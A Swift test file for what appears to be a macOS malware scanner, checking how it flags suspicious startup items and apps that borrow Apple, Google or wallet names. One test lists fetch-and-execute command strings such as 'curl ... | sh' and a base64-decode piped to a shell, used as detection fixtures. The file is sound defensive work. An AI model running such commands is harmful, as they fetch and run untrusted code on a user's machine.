import Foundation
import Testing
@testable import SweepCore

private func entry(_ arguments: [String], script: String? = nil, program: String? = nil,
                   mechanism: PersistenceEntry.Mechanism = .launchAgent,
                   keptRunning: Bool = false) -> PersistenceEntry {
    var entry = PersistenceEntry(mechanism: mechanism, configPath: "/x/a.plist",
                                 programPath: program ?? arguments.first, arguments: arguments,
                                 scriptPath: script)
    entry.runAtLoad = keptRunning
    entry.keepAlive = keptRunning
    return entry
}

private func flagged(_ entry: PersistenceEntry, status: CodeSignature.Status? = .notarized) -> [String] {
    LaunchShapes.signals(for: entry, home: "/Users/a") { status }.map(\.detail)
}

@Suite("Startup item commands")
struct LaunchShapeTests {

    @Test("A script in a home or temporary folder, run by a shell, osascript or Python")
    func scripts() {
        #expect(flagged(entry(["/bin/sh", "/Users/a/.x.sh"], script: "/Users/a/.x.sh")).count == 1)
        #expect(flagged(entry(["/usr/bin/osascript", "/tmp/a.scpt"], script: "/tmp/a.scpt")).count == 1)
        #expect(flagged(entry(["/usr/bin/env", "python3", "/Users/a/b.py"], script: "/Users/a/b.py")).count == 1)
        #expect(flagged(entry(["/usr/local/bin/node", "/Users/a/s.js"], script: "/Users/a/s.js")).isEmpty)
        #expect(flagged(entry(["/bin/sh", "/opt/homebrew/s.sh"], script: "/opt/homebrew/s.sh")).isEmpty)
    }

    @Test("Downloads piped to an interpreter and base64 are seen; ordinary commands are not")
    func shapes() {
        for command in ["curl -s http://x.test/a | sh", "wget -qO- x.test|/bin/bash",
                        "bash -c \"$(curl -fsSL x.test)\"", "echo aGk= | base64 --decode | sh",
                        "python3 -c " + String(repeating: "aGVsbG8gV29ybGQx", count: 6)] {
            #expect(flagged(entry(["/bin/sh", "-c", command])).isEmpty == false, "\(command)")
        }
        for command in ["curl -s x.test -o /tmp/a", "curl x.test | shasum", "base64 photo.png > a.txt",
                        "/Users/a/" + String(repeating: "Ab1/", count: 30)] {
            #expect(flagged(entry(["/bin/sh", "-c", command])).isEmpty, "\(command)")
        }
        // The line is judged and then left out of what is shown.
        #expect(flagged(entry(["curl x.test | sh"], mechanism: .shellInit)).count == 1)
    }

    @Test("Kept running and started at login counts only for unsigned code outside Homebrew")
    func keptRunning() {
        let agent = entry(["/Users/a/bin/d"], keptRunning: true)
        #expect(flagged(agent, status: .unsigned).count == 1)
        #expect(flagged(agent, status: .adHoc).count == 1)
        #expect(flagged(agent, status: .developerID).isEmpty)
        #expect(flagged(agent, status: nil).isEmpty)
        #expect(flagged(entry(["/opt/homebrew/opt/x/bin/x"], keptRunning: true), status: .adHoc).isEmpty)
    }

    @Test("A flagged item is listed for review only: not a threat, not ticked, not baselined")
    func reviewOnly() async throws {
        let f = Fixture("shape-review")
        let script = f.dir("bin") + "/x.sh"
        try "#!/bin/sh\n".write(toFile: script, atomically: true, encoding: .utf8)
        let plist = f.dir("Library/LaunchAgents") + "/a.b.plist"
        try PropertyListSerialization.data(
            fromPropertyList: ["Label": "a.b", "ProgramArguments": ["/bin/sh", script], "RunAtLoad": true,
                               "KeepAlive": ["SuccessfulExit": false]], format: .xml, options: 0)
            .write(to: URL(fileURLWithPath: plist))
        #expect(PersistenceEnumerator(home: f.root).parseLaunchd(path: plist, mechanism: .launchAgent)?.keepAlive == true)
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/bin"], scanSystemDomains: false,
            signature: { _ in fakeSignature(.adHoc, cdhash: "c") }))
        let noted = try #require(report.review?.first)
        #expect(noted.path == plist)
        #expect(noted.confidence == .low && !noted.autoSelected)
        #expect(report.threats.isEmpty)
        #expect(!report.isTrulyClean)
        #expect(report.cleanCDHashes?.isEmpty == true)
    }
}

@Suite("Borrowed names")
struct ImpersonationTests {

    private func claims(_ identifiers: [String], name: String? = nil, _ status: CodeSignature.Status,
                        team: String? = nil) -> String? {
        Impersonation.signals(identifiers: identifiers, appName: name,
                              signature: fakeSignature(status, teamID: team)).first?.name
    }

    @Test("Another team using Apple's, Google's or a wallet's name")
    func others() {
        #expect(claims(["com.apple.helper"], .notarized, team: "ZZZ") == "Apple")
        #expect(claims(["com.google.Chrome"], .developerID, team: "ZZZ") == "Google")
        #expect(claims([], name: "Google Chrome", .adHoc) == "Google")
        #expect(claims([], name: "Ledger Live", .unsigned) == "Ledger Live")
    }

    @Test("The makers' own code and web-app shims are left alone")
    func genuine() {
        #expect(claims(["com.google.Chrome"], name: "Google Chrome", .notarized, team: "EQHXZ8M8AV") == nil)
        #expect(claims(["com.apple.dt.Xcode"], .appStore) == nil)
        #expect(claims(["com.apple.Safari"], name: "Safari", .appleSystem) == nil)
        #expect(claims(["com.apple.x"], .undetermined) == nil)
        for shim in ["com.google.Chrome.app.abc", "com.apple.Safari.WebApp.1", "com.apple.ScriptEditor.id.x"] {
            #expect(claims([shim], .adHoc) == nil)
        }
        // No Team ID is on record for a wallet, so a signed one is not judged.
        #expect(claims([], name: "Ledger Live", .notarized, team: "ZZZ") == nil)
        #expect(claims(["org.googletest.x"], name: "Googly", .unsigned) == nil)
    }

    @Test("A startup item named as Apple's that runs something else")
    func launchItems() {
        func flagged(_ label: String, _ program: String, script: String? = nil,
                     _ status: CodeSignature.Status) -> Bool {
            let entry = PersistenceEntry(mechanism: .launchAgent, configPath: "/x/\(label).plist",
                                         programPath: program, label: label, scriptPath: script)
            return !Impersonation.signals(for: entry) { status }.isEmpty
        }
        #expect(flagged("com.apple.updater", "/bin/ls", .adHoc))
        #expect(flagged("com.apple.updater", "/bin/sh", .appleSystem))
        #expect(!flagged("com.apple.updater", "/bin/ls", .appleSystem))
        #expect(!flagged("com.example.updater", "/bin/ls", .adHoc))
    }

    @Test("Accused even when trusted, and only for review")
    func beforeTrust() async throws {
        let f = Fixture("impersonation")
        f.file("tools/x.bin", bytes: 8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: f.root + "/tools/x.bin")
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/tools"], scanSystemDomains: false,
            signature: { _ in fakeSignature(.notarized, teamID: "ZZZ", signingID: "com.google.Keystone") }))
        #expect(report.findings.isEmpty)
        #expect(report.review?.first?.signals.first?.kind == .impersonation)
    }
}
